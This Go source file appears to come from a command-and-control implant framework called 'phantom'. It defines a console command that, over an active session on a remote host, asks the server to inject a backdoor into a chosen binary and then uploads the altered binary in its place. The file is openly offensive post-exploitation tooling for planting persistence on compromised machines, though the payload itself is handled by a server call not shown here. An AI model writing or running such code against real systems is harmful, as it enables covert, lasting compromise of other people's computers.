package backdoor


import (
	"fmt"

	"github.com/cryptdefender3232/phantom/client/console"
	"github.com/cryptdefender3232/phantom/protobuf/clientpb"
	"github.com/spf13/cobra"
)

func BackdoorCmd(cmd *cobra.Command, con *console.PhantomClient, args []string) {
	session := con.ActiveTarget.GetSessionInteractive()
	if session == nil {
		return
	}

	remoteFilePath := args[0]
	if remoteFilePath == "" {
		con.PrintErrorf("Please provide a remote file path. See `help backdoor` for more info")
		return
	}

	profileName, _ := cmd.Flags().GetString("profile")

	grpcCtx, cancel := con.GrpcContext(cmd)
	defer cancel()

	ctrl := make(chan bool)
	msg := fmt.Sprintf("Backdooring %s ...", remoteFilePath)
	con.SpinUntil(msg, ctrl)
	backdoor, err := con.Rpc.Backdoor(grpcCtx, &clientpb.BackdoorReq{
		FilePath:    remoteFilePath,
		ProfileName: profileName,
		Request:     con.ActiveTarget.Request(cmd),
	})
	ctrl <- true
	<-ctrl
	if err != nil {
		con.PrintErrorf("%s\n", err)
		return
	}

	if backdoor.Response != nil && backdoor.Response.Err != "" {
		con.PrintErrorf("%s\n", backdoor.Response.Err)
		return
	}

	con.PrintInfof("Uploaded backdoor'd binary to %s\n", remoteFilePath)
}
